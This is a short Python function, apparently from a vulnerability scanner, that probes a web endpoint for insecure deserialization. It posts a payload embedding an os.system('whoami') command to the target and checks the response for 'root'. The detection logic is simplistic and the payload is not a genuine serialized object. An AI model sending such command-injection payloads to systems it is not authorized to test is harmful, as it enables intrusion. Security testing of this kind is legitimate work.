import requests

def scan(url):
    print(f"[*] Checking Insecure Deserialization vulnerability at: {url}")
    payload = "{'r': 'os.system(\"whoami\")'}"  # Example Python payload
    
    response = requests.post(f"{url}/api/deserialize", data=payload)
    
    if "root" in response.text:
        return "Insecure Deserialization vulnerability detected"
    return "No Insecure Deserialization vulnerability detected"
